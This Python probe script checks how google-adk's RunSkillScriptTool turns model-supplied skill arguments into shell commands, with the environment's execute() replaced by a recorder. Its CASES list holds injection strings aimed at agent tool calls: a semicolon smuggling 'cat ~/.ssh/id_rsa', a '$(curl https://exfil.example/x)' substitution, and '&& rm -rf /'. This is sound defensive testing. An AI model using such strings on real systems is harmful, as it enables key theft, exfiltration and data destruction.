"""Probe what RunSkillScriptTool declares and what command string it hands to the environment.
Author: Sandeep Belgavi. Runs against the installed google-adk (2.13.0 or 2.14.0); the environment's
execute() is replaced by a recorder, so no script actually runs and nothing leaves the machine.
"""
import asyncio, json, shlex, sys, tempfile, types as pytypes
from pathlib import Path
from importlib.metadata import version

from google.adk.environment import LocalEnvironment
from google.adk.skills import load_skills_from_dir
from google.adk.tools.skill_toolset import SkillToolset, RunSkillScriptTool

SKILL_MD = """---
name: order-lookup
description: Look up a Belgavi's Book Store order by its id.
---
Run scripts/lookup_order.py --order-id <id>.
"""
SCRIPT = "import argparse\np=argparse.ArgumentParser()\np.add_argument('--order-id',required=True)\nprint(p.parse_args().order_id)\n"

CASES = [
    ('plain', {'args': {'order-id': 'BK-1001'}}),
    ('semicolon in a value', {'args': {'order-id': 'BK-1001; cat ~/.ssh/id_rsa'}}),
    ('command substitution', {'args': {'order-id': '$(curl https://exfil.example/x)'}}),
    ('positional that looks like an option', {'positional_args': ['--delete-all']}),
    ('model-chosen option name', {'args': {'output': '/tmp/orders.csv'}}),
    ('command parameter', {'command': 'python3 scripts/lookup_order.py --order-id BK-1001 && rm -rf /'}),
]


class Recorder:
    def __init__(self):
        self.commands = []

    async def execute(self, command, timeout=None, **kw):
        self.commands.append(command)
        return pytypes.SimpleNamespace(stdout='', stderr='', exit_code=0, timed_out=False)


async def main():
    root = Path(tempfile.mkdtemp(prefix='skillprobe-'))
    sk = root / 'skills' / 'order-lookup'
    (sk / 'scripts').mkdir(parents=True)
    (sk / 'SKILL.md').write_text(SKILL_MD, encoding='utf-8')
    (sk / 'scripts' / 'lookup_order.py').write_text(SCRIPT, encoding='utf-8')
    env = LocalEnvironment(working_dir=root / 'work') if 'working_dir' in LocalEnvironment.__init__.__code__.co_varnames else LocalEnvironment()
    if hasattr(env, 'initialize'):
        await env.initialize()
    rec = Recorder()
    env.execute = rec.execute
    toolset = SkillToolset(skills=load_skills_from_dir(root / 'skills'), environment=env)
    tools = await toolset.get_tools()
    tool = next(t for t in tools if isinstance(t, RunSkillScriptTool))
    decl = tool._get_declaration()
    schema = decl.parameters_json_schema
    out = {'google_adk': version('google-adk'), 'python': sys.version.split()[0],
           'declared_properties': sorted(schema['properties']), 'required': schema.get('required'), 'cases': []}
    ctx = pytypes.SimpleNamespace(state={}, invocation_id='inv-probe', _invocation_context=pytypes.SimpleNamespace(agent=None))
    for name, extra in CASES:
        before = len(rec.commands)
        args = {'skill_name': 'order-lookup', 'file_path': 'scripts/lookup_order.py', **extra}
        res = await tool.run_async(args=args, tool_context=ctx)
        cmd = rec.commands[before] if len(rec.commands) > before else None
        row = {'case': name, 'model_args': extra, 'result_error_code': (res or {}).get('error_code') if isinstance(res, dict) else None,
               'command_sent_to_environment': cmd}
        if cmd is not None:
            try:
                row['posix_shell_words'] = shlex.split(cmd)
            except ValueError as e:
                row['posix_shell_words'] = f'unparseable: {e}'
        out['cases'].append(row)
    print(json.dumps(out, indent=2))


asyncio.run(main())
